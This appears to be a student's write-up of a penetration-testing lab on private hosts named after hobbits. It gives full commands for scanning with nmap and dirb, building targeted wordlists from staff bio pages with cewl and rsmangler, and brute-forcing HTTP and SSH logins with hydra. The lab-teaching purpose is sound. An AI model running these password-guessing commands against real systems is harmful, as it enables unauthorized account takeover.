10.0.5.21 has a listing of bios that can in turn be used in information gathering.  If successful you can gain access to hidden resources and possibly a login or two.
## NSLookup
Remember, that trick of using a specific DNS server (the one on shire), to lookup a hostname or reverse lookup an IP address?  The host we are interested in has the IP of 10.0.5.21.  Use nslookup or another comment to determine the actual hostname of the system as provided by DNS.
* In kali terminal, run 
```
nslookup -vc 10.0.5.23 10.0.5.22
```
### Deliverable 1.  Provide a screenshot that shows the lookup and reported hostname.
![image](https://user-images.githubusercontent.com/90120192/192560821-32b3b506-7d16-46ea-8ffc-218cc134435c.png)
***
# Password Guessing / Hacking Shire Staff
Running some quicker tests to try and uncover a few accounts that may be using easy-to-guess passwords may provide a simple initial foothold.  We will come back to other password-cracking techniques later in the exploit stage - as many of them are more beneficial once you have some access to the systems.
## CeWL
* Use cewl to create a custom wordlist for the shire bio pages of Frodo, Pippin, Bilbo and Samwise from http://10.0.5.21/bios.  Make sure you crawl the full page as opposed to the shortened version.
  - Run a depth of 1
  - Attempt to get passwords for each person
* In terminal:
```
cewl -d 1 http://10.0.5.21/bios/frodo -w frodo.txt
cewl -d 1 http://10.0.5.21/bios/bilbo -w bilbo.txt
cewl -d 1 http://10.0.5.21/bios/samwise -w samwise.txt
```
## RSmangler:
 rsmangler is a tool that takes wordlists and "mangles" them by adding, leet speak, numbers, years, mix case, special characters and various other flags.
```
rsmangler --file samwise.txt -x 12 -m 9  -l -s -e -i -p -u  -a --output samwise.mangled.txt
```
![image](https://user-images.githubusercontent.com/90120192/192571626-1bd76632-8643-469f-840d-c5d865a654a8.png)
### Deliverable 2: Using what you have during the reconnaissance modules, run a scan to determine any listening tcp services to include the service versions.  Provide a screenshot of both your command and results.
```
nmap -top-ports 100 10.0.5.23
```
![image](https://user-images.githubusercontent.com/90120192/192573289-c1161d53-2203-4cfc-a37d-b5614a1379a1.png)

Deliverable 3.  Let's see if we can get a little more information on your website such as hidden directories.  Research the dirb command and run it against the webserver.  Turn off recursion.   Provide a screenshot of anything secret you've found.

![image](https://user-images.githubusercontent.com/90120192/192577135-5ff8b7d9-a6e3-480b-be42-b8ec62ee248d.png)

```
dirb http://10.0.5.23 -r
```
* Navigate to output in Chrome
### Deliverable 4.  Provide a screenshot that displays a prompt when attempting to access a protected directory.

![image](https://user-images.githubusercontent.com/90120192/192577005-fd60cb36-fac8-4ee0-97b3-7edcd8a3317a.png)
***
# Cracking the http password
The usernames for our http password protected case will be just the first names for our characters.  Such as samwise, pippin, bilbo and frodo.
Start with one of the group member's output lists from rsmangler to try and guess passwords on the target server.  
## Hydra usage
```
hydra -l bilbo -P bilbo.mangled.txt -s 80 -f 10.0.5.21 http-get /admin/
hydra -l frodo -P frodo.mangled.txt -s 80 -f 10.0.5.23 http-get /admin/
hydra -l samwise -P samwise.mangled.txt -s 80 -f 10.0.5.23 http-get /admin/
```
![image](https://user-images.githubusercontent.com/90120192/192579498-2c8cae34-fa01-46b8-8dc5-a5df78b9c7e8.png)
This was the original output, but we know its wrong because we were given the hint that samwise's password starts with an R, as well as Bilbo's
* New strategy:
### Deliverable 5.  For at least 3 shire staff, bypass authentication on the protected directory using the tool of your choice.  Provide screenshot(s) showing the tool execution and the guessed password. (Make sure you validate all of these work)
![image](https://user-images.githubusercontent.com/90120192/193416244-a02848c4-1a2e-4d6a-9e05-0ff4403887fd.png)
![image](https://user-images.githubusercontent.com/90120192/193416365-3905ed42-d1da-4c10-8e49-ac2d1e6f816b.png)
![image](https://user-images.githubusercontent.com/90120192/193416557-c89df444-a31f-4d58-ab9c-501d791cecd9.png)
***
## Brute Forcing System Accounts
Hack the Hobbits' Linux accounts
```
cewl -d 1 http://10.0.5.21/bios/frodo -w frodo2.txt
cewl -d 1 http://10.0.5.21/bios/bilbo -w bilbo2.txt
cewl -d 1 http://10.0.5.21/bios/samwise -w samwise2.txt
cat bilbo.txt | egrep '^[A-Z]' >> bilbo2.txt
etc w/ other users
```
* (mangle these new txt files, then run hydra with them instead)
* Make sure to make new mangled files, dont reuse old ones
* Navigate to 10.0.5.23/admin in Chrome and login as each staff account
```
hydra -l bilbo.baggins -P bilbo.mangled.txt 10.0.5.21 -t 4 ssh
hydra -l frodo.baggins -P frodo.mangled.txt 10.0.5.21 -t 4 ssh
hydra -l samwise.gamgee -P samwise.mangled.txt 10.0.5.21 -t 4 ssh

ssh bilbo.baggins@10.0.5.21
ssh frodo.baggins@10.0.5.21
ssh samwise.gamgee@10.0.5.21
```
### Deliverable 6.  Submit screenshots of your tool of choice reporting successful ssh password guesses of at least 3 member's linux accounts.
![image](https://user-images.githubusercontent.com/90120192/193459818-ca22fff2-a284-4d24-8ee0-b5a2d5fb61cb.png)
Breaking in:

![image](https://user-images.githubusercontent.com/90120192/193459937-dc4b6e7c-fe92-482e-80c1-bcea209f23f5.png)
![image](https://user-images.githubusercontent.com/90120192/193459951-b9523073-7f80-488a-af3b-30af780983d6.png)
![image](https://user-images.githubusercontent.com/90120192/193460000-de630328-8f9f-4f11-88e8-6a43da08aa82.png)

***
### Deliverable 7 - Journal.  Create a content page on password guessing and cracking.  Provide a link to the page.  Make sure to include
* You're looking at it
### Deliverable 8
* Are your own passwords guessable?
  - No, I dont even know my own passwords
* Are they repeated over multiple systems and services?
  - No
* Are they included in lists such as rockyou?  
  - Last time I checked, no
* How can you improve your password tradecraft?
  - Keep using my password manager
* What are you doing right?
  - I use a PM




